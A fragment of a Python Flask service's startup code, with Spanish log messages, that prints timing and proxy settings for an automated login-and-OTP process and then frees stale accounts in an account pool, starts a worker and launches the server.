    logger.info(f"   POST_LOGIN_SETTLE: {POST_LOGIN_SETTLE}s")
    logger.info(f"   POST_OTP_REDIRECT_WAIT: {POST_OTP_REDIRECT_WAIT}s")
    logger.info(f"   OTP_WAIT: {OTP_WAIT}s")
    logger.info(f"   DEBUG_BROWSE_TOKEN: {'✅ configurado' if DEBUG_BROWSE_TOKEN else '❌ NO configurado'}")
    logger.info(f"   PROXY: {'✅ ' + PROXY_HOST + ':' + PROXY_PORT if PROXY_ENABLED else '❌ OFF (recomendado OFF para login)'}")
    logger.info("=" * 70)

    try:
        recovered = account_store.recover_stale_in_use(minutes=0)
        if recovered:
            logger.warning(f"🔄 Liberadas {recovered} cuentas in_use")
    except Exception:
        pass

    _force_all_ready_on_boot()
    _ensure_worker()
    logger.info(f"📊 Stats: {account_store.stats()}")
    logger.info(f"🚀 v8.0 puerto {port}")
    app.run(host='0.0.0.0', port=port, threaded=True)